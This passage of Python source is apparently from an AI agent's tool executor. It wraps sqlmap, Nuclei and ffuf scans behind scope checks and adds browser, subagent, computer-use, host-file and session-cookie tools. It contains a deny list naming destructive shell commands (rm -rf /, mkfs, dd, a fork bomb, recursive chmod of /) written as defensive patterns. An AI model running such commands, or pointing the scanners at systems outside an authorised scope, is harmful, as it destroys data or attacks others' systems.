        if not all_params:
            output += "[-] No parameters discovered.\n"
        else:
            sources: dict[str, list[DiscoveredParam]] = {}
            for p in all_params:
                sources.setdefault(p.source, []).append(p)
            for src, plist in sources.items():
                output += f"[{src.upper()}] {len(plist)} parameters:\n"
                for p in plist[:20]:
                    output += f"  {p.method:4s} {p.name:20s} -> {p.endpoint[:50]}{' (' + p.input_type + ')' if p.input_type != 'text' else ''}\n"
                if len(plist) > 20:
                    output += f"  ... and {len(plist) - 20} more\n"
                output += "\n"
        return ToolResult(ok=True, output=output,
                         metadata={"parameters": len(all_params), "sources": list(set(p.source for p in all_params))})

    # ---- External SQLMap (New) ----

    async def _run_sqlmap(self, action: Action) -> ToolResult:
        path = action.path or "/"
        url = urljoin(self.target, path)
        self.scope.assert_url_allowed(url)
        output = f"Launching sqlmap against {url}...\n\n"
        try:
            from ccode.integrations import run_sqlmap, SQLMapResult
            # Extract cookies from session
            cookie_str = "; ".join(
                f"{c.name}={c.value}"
                for c in list(self.cookie_jar.jar)
            ) if self.cookie_jar.jar else ""
            result = await run_sqlmap(
                url=url,
                method=action.method or "GET",
                data=json.dumps(action.data) if action.data else "",
                cookie=cookie_str,
                level=2,
                risk=1,
            )
            if result.vulnerable:
                output += f"[!] SQL INJECTION FOUND!\n"
                output += f"    Parameter: {result.parameter}\n"
                output += f"    Technique: {result.technique}\n"
                output += f"    DBMS: {result.dbms}\n"
                output += f"    Payload: {result.payload}\n"
                self._add_vuln(
                    f"SQL Injection ({result.technique})", "critical", url,
                    f"sqlmap confirmed: param={result.parameter}, technique={result.technique}, dbms={result.dbms}",
                    "Use parameterized queries."
                )
            else:
                output += "[-] sqlmap found no injection.\n"
            if result.errors:
                output += f"\nErrors: {', '.join(result.errors)}\n"
        except Exception as e:
            output += f"Error running sqlmap: {e}\n"
        return ToolResult(ok=True, output=output,
                         metadata={"vulnerable": result.vulnerable if 'result' in dir() else False})

    # ---- External Nuclei (New) ----

    async def _run_nuclei(self, action: Action) -> ToolResult:
        self.scope.assert_url_allowed(self.target)
        output = f"Launching Nuclei against {self.target}...\n\n"
        try:
            from ccode.integrations import run_nuclei
            result = await run_nuclei(target=self.target)
            if result.findings:
                output += f"[!] {len(result.findings)} findings:\n\n"
                for f in result.findings:
                    output += f"  [{f.severity.upper()}] {f.name}\n"
                    output += f"       Endpoint: {f.endpoint}\n"
                    output += f"       Matched: {f.matched}\n\n"
                    self._add_vuln(
                        f"Nuclei: {f.name}", f.severity, f.endpoint,
                        f.matched, f.description
                    )
            else:
                output += "[-] No findings.\n"
            if result.errors:
                output += f"\nErrors: {', '.join(result.errors)}\n"
        except Exception as e:
            output += f"Error running nuclei: {e}\n"
        return ToolResult(ok=True, output=output,
                         metadata={"findings": result.findings if 'result' in dir() else []})

    # ---- External FFUF (New) ----

    async def _run_external_dirscan(self, action: Action) -> ToolResult:
        self.scope.assert_url_allowed(self.target)
        output = f"Launching ffuf directory scan on {self.target}...\n\n"
        try:
            from ccode.integrations import run_ffuf
            result = await run_ffuf(url=self.target)
            if result.matches:
                output += f"[!] {len(result.matches)} paths found:\n\n"
                for m in result.matches:
                    output += f"  [{m.status}] {m.path:40s} ({m.size} bytes)\n"
            else:
                output += "[-] No paths discovered.\n"
            if result.errors:
                output += f"\nErrors: {', '.join(result.errors)}\n"
        except Exception as e:
            output += f"Error running ffuf: {e}\n"
        return ToolResult(ok=True, output=output,
                         metadata={"paths_found": result.matches if 'result' in dir() else []})


    # ---- Rate Limiting & UA Rotation ----

    async def _on_outgoing_request(self, request: httpx.Request) -> None:
        await self._rate_limit()

    async def _rate_limit(self):
        """Enforce rate limiting between requests safely under concurrency."""
        if self.rate_limit_ms <= 0:
            return
        async with self._rate_lock:
            now = _time_module.monotonic()
            elapsed = (now - self._last_request_time) * 1000
            if elapsed < self.rate_limit_ms:
                await asyncio.sleep((self.rate_limit_ms - elapsed) / 1000)
            self._last_request_time = _time_module.monotonic()

    def _random_ua_headers(self, extra: dict[str, str] | None = None) -> dict[str, str]:
        """Return headers with a random User-Agent."""
        headers = {"User-Agent": _random.choice(USER_AGENTS)}
        if extra:
            headers.update(extra)
        return headers

    def _get_proxy_arg(self) -> str:
        """Return proxy argument for external tools."""
        return self.proxy_url if self.proxy_url else ""


    # ---- Local host control ("control computer") ----

    # Catastrophic patterns that are refused outright.
    HOST_COMMAND_DENYLIST = [
        r"\brm\s+-(?:rf|fr)\s+/(?:\s|$)",
        r"\bmkfs(\.[a-z0-9]+)?\b",
        r"\bdd\s+if=",
        r">\s*/dev/(?:sd|nvme|disk)",
        r":\(\)\s*\{",                       # fork bomb
        r"\b(?:shutdown|halt|poweroff)\b",
        r"\breboot\b",
        r"\bchmod\s+-R\s+(?:777|000)\s+/",
        r"\bchown\s+-R\b.{0,40}\s+/(?:\s|$)",
    ]

    def _host_info(self, action: Action) -> ToolResult:
        import os
        import platform
        import shutil
        import socket

        lines = [f"platform : {platform.platform()}",
                 f"system   : {platform.system()} {platform.release()}",
                 f"machine  : {platform.machine()}",
                 f"hostname : {socket.gethostname()}",
                 f"user     : {os.environ.get('USER') or os.environ.get('USERNAME') or 'unknown'}",
                 f"home     : {str(Path.home())}",
                 f"cwd      : {os.getcwd()}",
                 f"python   : {platform.python_version()}"]
        try:
            usage = shutil.disk_usage(str(Path.home()))
            lines.append(f"disk     : total {usage.total // (1 << 30)} GiB, "
                         f"used {usage.used // (1 << 30)} GiB, "
                         f"free {usage.free // (1 << 30)} GiB")
        except Exception:
            pass
        try:
            ifaces = socket.if_nameindex()
            lines.append(f"interfaces: {', '.join(name for _, name in ifaces[:20])}")
        except Exception:
            pass
        try:
            import getpass
            lines.append(f"login    : {getpass.getuser()}")
        except Exception:
            pass
        return ToolResult(ok=True, output="\n".join(lines), metadata={"host_info": True})

    def _host_file_read(self, action: Action) -> ToolResult:
        import os
        raw = (action.path or "").strip()
        if not raw:
            return ToolResult(ok=False, output="No path supplied.", metadata={})
        expanded = Path(os.path.expanduser(raw))
        target = (expanded if expanded.is_absolute() else Path(self.terminal.cwd) / expanded).resolve()
        if not target.exists():
            return ToolResult(ok=False, output=f"No such file: {target}", metadata={})
        if target.is_dir():
            return self._host_folder_read(action)
        try:
            if target.stat().st_size > 2 * 1024 * 1024:
                return ToolResult(ok=False,
                                  output=f"File is {target.stat().st_size} bytes — too large to preview "
                                         f"(limit 2 MiB).",
                                  metadata={"size": target.stat().st_size})
            data = target.read_bytes()
        except Exception as exc:
            return ToolResult(ok=False, output=f"Cannot read {target}: {exc}", metadata={})
        from ccode.context_policy import remember_file
        digest = hashlib.sha256(data).hexdigest()
        remember_file(target, digest)
        if b"\x00" in data[:4096]:
            return ToolResult(ok=True,
                              output=f"[binary file] {target} — {len(data)} bytes, "
                                     f"sha256={digest}",
                              metadata={"binary": True, "size": len(data)})
        text = data.decode("utf-8", "replace")
        preview = text[:20000]
        start_line = 1
        end_line = max(1, preview.count("\n") + (0 if preview.endswith("\n") else 1))
        return ToolResult(ok=True, output=preview,
                          metadata={"path": str(target), "size": len(data),
                                    "start_line": start_line, "end_line": end_line,
                                    "truncated": len(text) > 20000})

    def _project_file_search(self, action: Action) -> ToolResult:
        from ccode.project_files import search_project_files
        try:
            result = search_project_files(action.query or '', action.path or '.')
            lines = result['matches']
            header = f"在 {result['path']} 扫描 {result['files_scanned']} 个文件，找到 {result['total_matches']} 条匹配："
            body = '\n'.join(lines) if lines else '（无匹配结果）'
            if result['truncated']:
                body += f"\n[仅展示前 {len(lines)} 条，还有 {result['total_matches'] - len(lines)} 条未显示；请缩小 path 或使用更精确的 query]"
            return ToolResult(ok=True, output=header + '\n' + body, metadata={k: v for k, v in result.items() if k != 'matches'})
        except (ValueError, OSError) as exc:
            return ToolResult(ok=False, output=str(exc))

    def _project_file_outline(self, action: Action) -> ToolResult:
        from ccode.project_files import outline_project_file
        try:
            result = outline_project_file(action.path or '')
            symbols = result.get('symbols') or []
            lines = [
                f"Outline: {result['path']} ({result['language']} · {result['total_lines']} lines · {result['size_bytes']:,} bytes · {len(symbols)} symbols"
                + (" [truncated]" if result.get('truncated') else "") + ")"
            ]
            for sym in symbols:
                span = f"L{sym['start_line']}-L{sym['end_line']}" if sym.get('end_line') and sym['end_line'] != sym['start_line'] else f"L{sym['start_line']}"
                lines.append(f"  {span} [{sym['kind']}] {sym['name']}")
            if not symbols:
                lines.append("  (未检测到顶层符号，可直接用 project_file_read 按 start_line/end_line 分段阅读)")
            return ToolResult(ok=True, output='\n'.join(lines), metadata=result)
        except (ValueError, OSError, UnicodeError) as exc:
            return ToolResult(ok=False, output=str(exc))

    def _project_file_read(self, action: Action) -> ToolResult:
        from ccode.project_files import read_project_file_slice
        try:
            result = read_project_file_slice(
                action.path or '',
                start_line=action.start_line,
                end_line=action.end_line,
                offset=action.offset,
            )
            page = str(result.pop('page', ''))
            output = json.dumps(result, ensure_ascii=False) + '\n' + page
            if result.get('mode') == 'lines':
                if result.get('has_more'):
                    output += f"\n[已读取第 {result['start_line']}–{result['end_line']} 行（共 {result['total_lines']} 行）；可传 start_line={result['next_start_line']} 继续阅读]"
            elif result.get('next_offset') is not None:
                output += '\n[请使用 next_offset 继续读取；尚未读取完整文件]'
            return ToolResult(ok=True, output=output, metadata=result)
        except (ValueError, OSError, UnicodeError) as exc:
            return ToolResult(ok=False, output=str(exc))

    def _project_file_patch(self, action: Action) -> ToolResult:
        from ccode.project_files import patch_project_file
        try:
            result = patch_project_file(action.path or '', action.edits, action.expected_sha256)
            return ToolResult(ok=True, output='片段已修改：' + json.dumps(result, ensure_ascii=False), metadata=result)
        except (ValueError, OSError, UnicodeError) as exc:
            return ToolResult(ok=False, output=str(exc))

    def _project_file_write(self, action: Action) -> ToolResult:
        from ccode.project_files import write_project_file
        try:
            if action.content is None:
                raise ValueError('必须提供 content')
            result = write_project_file(action.path or '', action.content, action.expected_sha256)
            return ToolResult(ok=True, output='文件已写入：' + json.dumps(result, ensure_ascii=False), metadata=result)
        except (ValueError, OSError, UnicodeError) as exc:
            return ToolResult(ok=False, output=str(exc))

    def _host_folder_read(self, action: Action) -> ToolResult:
        from ccode.context_policy import remember_file
        from ccode.folders import read_folder
        from ccode.project_files import project_root, target_path
        try:
            path = str(target_path(action.path or '.')) if project_root.get() else action.path or '.'
            result = read_folder(path, cwd=self.terminal.cwd, offset=action.offset)
            base_dir = Path(result["path"])
            page_files = re.findall(r"--- FILE: (.+?) ---", result.get("output") or "")
            if not page_files:
                page_files = [e["path"] for e in (result.get("entries") or []) if e.get("kind") == "file"][:64]
            for rel in page_files[:128]:
                remember_file(base_dir / rel)
            return ToolResult(ok=True, output=result['output'],
                              metadata={k:v for k,v in result.items() if k not in {'output', 'entries'}})
        except (ValueError, OSError) as exc:
            return ToolResult(ok=False, output=str(exc), metadata={})

    def _host_file_list(self, action: Action) -> ToolResult:
        import os
        raw = (action.path or ".").strip() or "."
        expanded = Path(os.path.expanduser(raw))
        target = (expanded if expanded.is_absolute() else Path(self.terminal.cwd) / expanded).resolve()
        if not target.exists():
            return ToolResult(ok=False, output=f"No such directory: {target}", metadata={})
        if not target.is_dir():
            return ToolResult(ok=False, output=f"'{target}' is not a directory.", metadata={})
        rows: list[str] = []
        try:
            entries = sorted(target.iterdir(), key=lambda p: p.name.lower())[:200]
        except Exception as exc:
            return ToolResult(ok=False, output=f"Cannot list {target}: {exc}", metadata={})
        for entry in entries:
            try:
                stat = entry.stat()
                kind = "d" if entry.is_dir() else "-"
                size = stat.st_size
                mtime = datetime.fromtimestamp(stat.st_mtime).strftime("%Y-%m-%d %H:%M")
                rows.append(f"{kind} {size:>12,}  {mtime}  {entry.name}")
            except Exception:
                rows.append(f"? {entry.name}")
        header = f"{target}  ({len(rows)} entries)\n"
        return ToolResult(ok=True, output=header + "\n".join(rows),
                          metadata={"path": str(target), "count": len(rows)})

    # ---- Runtime Subagents, Built-in Browser & Computer Use Tools ----

    def _runtime_ctx(self) -> dict[str, Any]:
        from ccode.project_files import project_root
        from ccode.terminal import terminal_context

        req_var = _RUNTIME_SERVICES.get("active_request_var")
        req = req_var.get() if req_var is not None else None
        cid = (
            getattr(req, "conversation_id", None)
            or self.terminal_session_id
            or terminal_context.get()
            or "default"
        )
        sandbox = _RUNTIME_SERVICES.get("sandbox")
        mode = getattr(req, "sandbox_mode", None)
        if not mode and sandbox is not None:
            try:
                mode = sandbox.get_mode(cid, fallback_chat_mode=getattr(req, "mode", "agent"))
            except Exception:
                mode = "workspace"
        return {
            "request": req,
            "conversation_id": str(cid),
            "sandbox": sandbox,
            "sandbox_mode": str(mode or "workspace"),
            "chat_mode": str(getattr(req, "mode", "agent") or "agent").strip().lower(),
            "folder_path": getattr(req, "folder_path", None) or project_root.get(),
            "browser": _RUNTIME_SERVICES.get("browser"),
            "subagents": _RUNTIME_SERVICES.get("subagents"),
            "computer_use": _RUNTIME_SERVICES.get("computer_use"),
        }

    def _check_browser_permission(self, ctx: dict[str, Any], *, mutating: bool) -> str | None:
        sandbox = ctx["sandbox"]
        if sandbox is not None and getattr(sandbox, "is_fail_closed", False):
            return "沙箱隔离未就绪（失败封闭），禁止访问内建浏览器。"
        mode = ctx["sandbox_mode"]
        if mode in {"chat_only", "isolated"}:
            return f"当前沙箱模式（{mode}）禁止使用内建浏览器，请切换至工作区、办公或 Computer Use 模式。"
        if mutating and (mode == "read_only" or ctx["chat_mode"] == "plan"):
            return "只读 / 规划模式下不允许对网页执行导航、点击或输入操作（仅允许 browser_snapshot / browser_screenshot）。"
        return None

    @staticmethod
    def _format_browser_snapshot(snap: dict[str, Any]) -> str:
        url = str(snap.get("url") or "")
        title = str(snap.get("title") or "")
        lines = [f"URL: {url}", f"Title: {title}"]
        flags: list[str] = []
        if snap.get("looks_like_login_page") or snap.get("has_password_field"):
            flags.append("LOGIN_PAGE_DETECTED (let user sign in manually in Built-in Browser)")
        if snap.get("looks_like_captcha"):
            flags.append("CAPTCHA_DETECTED (stop and ask user to complete verification)")
        if flags:
            lines.append("Flags: " + " | ".join(flags))
        elements = snap.get("elements") or []
        if elements:
            lines.append(f"\nInteractive elements ({len(elements)}):")
            for el in elements[:60]:
                ref = el.get("ref")
                tag = el.get("tag") or ""
                role = el.get("role") or ""
                etype = el.get("type") or ""
                label = str(el.get("text") or el.get("label") or el.get("placeholder") or el.get("aria_label") or "").strip()[:80]
                href = str(el.get("href") or "")[:90]
                meta_tag = "/".join(p for p in (tag, role, etype) if p)
                row = f"  [{ref}] <{meta_tag}> {label}"
                if href:
                    row += f" -> {href}"
                lines.append(row)
        text = str(snap.get("text") or "").strip()
        if text:
            lines.append("\nVisible text:\n" + text)
        return "\n".join(lines)

    async def _invoke_subagent(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        mgr = ctx["subagents"]
        if mgr is None:
            return ToolResult(ok=False, output="子代理编排器尚未初始化。")
        stype = (action.subagent_type or "research").strip().lower()
        prompt = (action.prompt or action.message or "").strip()
        if not prompt:
            return ToolResult(ok=False, output="invoke_subagent 需要提供 prompt 参数。")
        if ctx["chat_mode"] == "plan" and stype not in {"research", "reviewer"}:
            return ToolResult(ok=False, output=f"规划模式（只读）仅允许启动 research / reviewer 子代理，不允许 {stype}。")
        try:
            pinned_model = (action.model or "").strip()
            rec = await mgr.spawn(
                parent_conversation_id=ctx["conversation_id"],
                subagent_type=stype,
                prompt=prompt,
                role=action.role or "",
                workspace=action.workspace or "inherit",
                parent_request=ctx["request"],
                parent_sandbox_mode=ctx["sandbox_mode"],
                parent_folder_path=ctx["folder_path"],
                wait=bool(action.wait),
                timeout=float(action.timeout or 180),
                model=pinned_model,
                auto_model=not bool(pinned_model),
            )
        except Exception as exc:
            return ToolResult(ok=False, output=f"启动子代理失败：{_err_text(exc)}")
        meta = {
            "subagent_id": rec.subagent_id,
            "subagent_type": rec.subagent_type,
            "role": rec.role,
            "model": rec.model,
            "status": rec.status,
            "workspace_mode": rec.workspace_mode,
            "workspace_root": rec.workspace_root,
            "duration_ms": rec.duration_ms,
        }
        if not action.wait and rec.status in {"queued", "running"}:
            return ToolResult(
                ok=True,
                output=(
                    f"已启动后台子代理 {rec.subagent_id}（类型：{rec.subagent_type}，角色：{rec.role}，"
                    f"工作区：{rec.workspace_mode}）。使用 subagent_status(subagent_id={rec.subagent_id!r}) 查询进度与结果。"
                ),
                metadata=meta,
            )
        ok = rec.status == "completed"
        body = rec.output if ok else (rec.error or rec.output or f"子代理状态：{rec.status}")
        header = (
            f"[Subagent {rec.subagent_id} · {rec.subagent_type} ({rec.role}) · {rec.status} · {rec.duration_ms}ms]\n"
        )
        return ToolResult(ok=ok, output=header + body, metadata=meta)

    async def _subagent_status(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        mgr = ctx["subagents"]
        if mgr is None:
            return ToolResult(ok=False, output="子代理编排器尚未初始化。")
        sid = (action.subagent_id or "").strip()
        if sid:
            rec = mgr.get(sid)
            if rec is None:
                return ToolResult(ok=False, output=f"未找到子代理：{sid}")
            d = rec.to_dict(include_output=True)
            lines = [
                f"Subagent: {d['subagent_id']} ({d['subagent_type']} · {d['role']})",
                f"Status: {d['status']} · {d['duration_ms']}ms · workspace={d['workspace_mode']}",
            ]
            if d.get("summary"):
                lines.append(f"Summary: {d['summary']}")
            if d.get("error"):
                lines.append(f"Error: {d['error']}")
            if d.get("output"):
                lines.append("\nOutput:\n" + str(d["output"]))
            return ToolResult(ok=True, output="\n".join(lines), metadata=d)
        items = mgr.list_for(ctx["conversation_id"])
        if not items:
            return ToolResult(ok=True, output="当前对话尚未创建任何子代理。", metadata={"subagents": []})
        lines = [f"当前对话共 {len(items)} 个子代理："]
        for it in items:
            lines.append(
                f"- {it['subagent_id']} [{it['status']}] {it['subagent_type']} ({it['role']}) · "
                f"{it['duration_ms']}ms · {it.get('summary', '')[:90]}"
            )
        return ToolResult(ok=True, output="\n".join(lines), metadata={"subagents": items})

    async def _send_subagent_message(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        mgr = ctx["subagents"]
        if mgr is None:
            return ToolResult(ok=False, output="子代理编排器尚未初始化。")
        sid = (action.subagent_id or "").strip()
        msg = (action.message or action.prompt or "").strip()
        if not sid or not msg:
            return ToolResult(ok=False, output="send_subagent_message 需要提供 subagent_id 与 message。")
        try:
            rec = await mgr.send_message(sid, msg, parent_request=ctx["request"], wait=bool(action.wait))
        except Exception as exc:
            return ToolResult(ok=False, output=f"向子代理发送消息失败：{_err_text(exc)}")
        ok = rec.status == "completed" or (not action.wait and rec.status == "running")
        meta = {"subagent_id": rec.subagent_id, "subagent_type": rec.subagent_type, "role": rec.role, "status": rec.status}
        body = rec.output if rec.output else (rec.error or f"状态：{rec.status}")
        return ToolResult(ok=ok, output=f"[Subagent {rec.subagent_id} · {rec.status}]\n{body}", metadata=meta)

    async def _kill_subagent(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        mgr = ctx["subagents"]
        if mgr is None:
            return ToolResult(ok=False, output="子代理编排器尚未初始化。")
        sid = (action.subagent_id or "").strip()
        if not sid:
            return ToolResult(ok=False, output="kill_subagent 需要提供 subagent_id。")
        killed = await mgr.kill(sid)
        if not killed:
            return ToolResult(ok=False, output=f"未找到子代理：{sid}")
        return ToolResult(ok=True, output=f"已终止子代理 {sid}。", metadata={"subagent_id": sid, "status": "cancelled"})

    async def _browser_open(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=True)
        if err:
            return ToolResult(ok=False, output=err)
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        raw_url = (action.url or action.path or "").strip()
        if not raw_url:
            return ToolResult(ok=False, output="browser_open 需要提供 url 参数。")
        try:
            nav = await browser.navigate(raw_url)
            snap = await browser.snapshot(max_elements=45, max_text=3200)
        except Exception as exc:
            return ToolResult(ok=False, output=f"内建浏览器打开页面失败：{_err_text(exc)}")
        final_url = str(snap.get("url") or nav.get("url") or raw_url)
        title = str(snap.get("title") or nav.get("title") or "")
        return ToolResult(
            ok=True,
            output=self._format_browser_snapshot(snap),
            metadata={"open_browser": True, "url": final_url, "title": title},
        )

    async def _browser_snapshot(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=False)
        if err:
            return ToolResult(ok=False, output=err)
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        try:
            snap = await browser.snapshot(max_elements=80, max_text=4500)
        except Exception as exc:
            return ToolResult(ok=False, output=f"读取内建浏览器页面快照失败：{_err_text(exc)}")
        return ToolResult(
            ok=True,
            output=self._format_browser_snapshot(snap),
            metadata={"open_browser": True, "url": str(snap.get("url") or ""), "title": str(snap.get("title") or "")},
        )

    async def _browser_click(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=True)
        if err:
            return ToolResult(ok=False, output=err)
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        try:
            res = await browser.click(
                ref=action.ref,
                selector=action.selector,
                x=action.x,
                y=action.y,
                label=action.label or "",
            )
        except Exception as exc:
            return ToolResult(ok=False, output=f"点击页面元素失败：{_err_text(exc)}")
        out = (
            f"已点击「{res.get('label') or action.label or action.ref or action.selector or '坐标'}」"
            f" -> 当前页面：{res.get('title') or ''} ({res.get('url') or ''})"
        )
        return ToolResult(
            ok=bool(res.get("ok", True)),
            output=out,
            metadata={"open_browser": True, "url": str(res.get("url") or ""), "title": str(res.get("title") or ""), "navigated": bool(res.get("navigated"))},
        )

    async def _browser_type(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=True)
        if err:
            return ToolResult(ok=False, output=err)
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        text = action.text if action.text is not None else (action.content or "")
        if not text:
            return ToolResult(ok=False, output="browser_type 需要提供 text 参数。")
        try:
            res = await browser.type_text(
                text,
                ref=action.ref,
                selector=action.selector,
                clear=bool(action.clear),
                submit=bool(action.submit),
                label=action.label or "",
            )
        except Exception as exc:
            return ToolResult(ok=False, output=f"输入网页文本失败：{_err_text(exc)}")
        out = f"已输入文本（submit={bool(action.submit)}）-> 当前页面：{res.get('title') or ''} ({res.get('url') or ''})"
        return ToolResult(
            ok=bool(res.get("ok", True)),
            output=out,
            metadata={"open_browser": True, "url": str(res.get("url") or ""), "title": str(res.get("title") or "")},
        )

    async def _browser_scroll(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=True)
        if err:
            return ToolResult(ok=False, output=err)
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        direction = "up" if (action.direction or "down").lower() == "up" else "down"
        amount = max(80, min(int(action.amount or 520), 2000))
        try:
            res = await browser.scroll(direction=direction, amount=amount)
        except Exception as exc:
            return ToolResult(ok=False, output=f"滚动网页失败：{_err_text(exc)}")
        return ToolResult(
            ok=bool(res.get("ok", True)),
            output=f"已向{'上' if direction == 'up' else '下'}滚动 {amount}px。",
            metadata={"open_browser": True, "direction": direction, "amount": amount},
        )

    async def _browser_screenshot(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=False)
        if err:
            return ToolResult(ok=False, output=err)
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        try:
            shot = await browser.capture_screenshot()
        except Exception as exc:
            return ToolResult(ok=False, output=f"内建浏览器截图失败：{_err_text(exc)}")
        out = (
            f"已截取当前网页视图（{shot.get('width')}x{shot.get('height')}）\n"
            f"URL: {shot.get('page_url') or ''}\n"
            f"Title: {shot.get('title') or ''}\n"
            f"Preview: {shot.get('url') or ''}"
        )
        return ToolResult(
            ok=True,
            output=out,
            metadata={
                "open_browser": True,
                "url": str(shot.get("page_url") or ""),
                "screenshot_url": str(shot.get("url") or ""),
                "shot_id": str(shot.get("shot_id") or ""),
                "image_path": str(shot.get("path") or ""),
            },
        )

    async def _browser_delegate(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        err = self._check_browser_permission(ctx, mutating=True)
        if err:
            return ToolResult(ok=False, output=err)
        mgr = ctx["subagents"]
        prompt = (action.prompt or action.message or "").strip()
        if action.url and action.url.strip() and action.url.strip() not in prompt:
            prompt = f"先访问 {action.url.strip()}，然后完成任务：{prompt}"
        if not prompt:
            return ToolResult(ok=False, output="browser_delegate 需要提供 prompt 参数。")
        if mgr is not None:
            try:
                rec = await mgr.spawn(
                    parent_conversation_id=ctx["conversation_id"],
                    subagent_type="browser",
                    prompt=prompt,
                    role="浏览器代理",
                    parent_request=ctx["request"],
                    parent_sandbox_mode=ctx["sandbox_mode"],
                    parent_folder_path=ctx["folder_path"],
                    wait=True,
                    timeout=float(action.timeout or 240),
                    auto_model=True,
                )
            except Exception as exc:
                return ToolResult(ok=False, output=f"浏览器子代理启动失败：{_err_text(exc)}")
            ok = rec.status == "completed"
            return ToolResult(
                ok=ok,
                output=rec.output or rec.error or f"浏览器子代理状态：{rec.status}",
                metadata={"open_browser": True, "subagent_id": rec.subagent_id, "subagent_type": "browser", "status": rec.status},
            )
        browser = ctx["browser"]
        if browser is None:
            return ToolResult(ok=False, output="内建浏览器服务尚未初始化。")
        from ccode.api_models import ChatRequest
        from ccode.browser.agent import BrowserAgentRun
        sub_req = (
            ctx["request"].model_copy(update={"message": prompt, "mode": "agent", "use_tools": True, "browser_open": True})
            if ctx["request"] is not None
            else ChatRequest(conversation_id=ctx["conversation_id"], message=prompt, sandbox_mode=ctx["sandbox_mode"])
        )
        run = BrowserAgentRun(browser, sub_req, lambda *_a, **_kw: None)
        reply = await run.run()
        return ToolResult(ok=run.status == "completed", output=reply, metadata={"open_browser": True, "status": run.status})

    async def _computer_use_task(self, action: Action) -> ToolResult:
        ctx = self._runtime_ctx()
        sandbox = ctx["sandbox"]
        if sandbox is not None and getattr(sandbox, "is_fail_closed", False):
            return ToolResult(ok=False, output="沙箱隔离未就绪（失败封闭），禁止执行桌面操控。")
        mode = ctx["sandbox_mode"]
        if mode in {"chat_only", "read_only", "isolated"} or ctx["chat_mode"] == "plan":
            return ToolResult(ok=False, output=f"当前模式（{mode}/{ctx['chat_mode']}）不允许执行桌面操控，请切换至工作区或 Computer Use 模式。")
        cu = ctx["computer_use"]
        if cu is None:
            return ToolResult(ok=False, output="Computer Use 桌面操控服务尚未初始化。")
        prompt = (action.prompt or action.message or "").strip()
        if not prompt:
            return ToolResult(ok=False, output="computer_use_task 需要提供 prompt 参数。")
        from ccode.api_models import ChatRequest
        from ccode.computer_use.agent_loop import DesktopRun, intent as desktop_intent
        sub_req = (
            ctx["request"].model_copy(update={"message": prompt, "mode": "agent", "use_tools": True, "sandbox_mode": "computer_use"})
            if ctx["request"] is not None
            else ChatRequest(conversation_id=ctx["conversation_id"], message=prompt, sandbox_mode="computer_use")
        )
        locked = bool(cu._session(sub_req.conversation_id).authorized_hwnd)
        kind = desktop_intent(sub_req, has_authorized_window=locked) or "observe"
        if kind == "enable":
            kind = "observe"
        run = DesktopRun(cu, sub_req, lambda *_a, **_kw: None)
        try:
            reply = await run.run(kind)
        except Exception as exc:
            return ToolResult(ok=False, output=f"桌面操控任务失败：{_err_text(exc)}")
        return ToolResult(
            ok=run.status == "completed",
            output=reply,
            metadata={"status": run.status, "completed_steps": len(run.completed)},
        )

    async def close(self) -> None:
        await self.client.aclose()

    # ---- Session Management ----

    def _view_session(self, action: Action) -> ToolResult:
        """View current session cookies."""
        if not self.cookie_jar.jar:
            return ToolResult(ok=True, output="No cookies in session.", metadata={"cookie_count": 0})
        cookies = list(self.cookie_jar.jar)
        output = f"Session Cookies ({len(cookies)}):\n\n"
        for c in cookies:
            output += f"  {c.name}: {c.value[:40]}{'...' if len(c.value)>40 else ''}\n"
            output += f"     Domain: {c.domain}, Path: {c.path}, Secure: {c.secure}, HttpOnly: {c.has_nonstandard_attr('HttpOnly') if hasattr(c, 'has_nonstandard_attr') else '?'}\n"
        return ToolResult(ok=True, output=output, metadata={"cookie_count": len(cookies)})

    def _clear_session(self, action: Action) -> ToolResult:
        """Clear all cookies from the session."""
        count = len(list(self.cookie_jar.jar)) if self.cookie_jar.jar else 0
        self.cookie_jar.clear()
        return ToolResult(ok=True, output=f"Cleared {count} cookies. Session reset.", metadata={"cleared": count})


# ---- Standalone helpers ----

def _determine_file_type(content: bytes) -> str:
    return _shared_file_type(content)


def _analyze_pe_header(content: bytes) -> dict[str, Any]:
    return analyze_file_header(content)


def _extract_strings(content: bytes, min_length: int = 4) -> list[str]:
    return _shared_extract_strings(content, min_length=min_length)
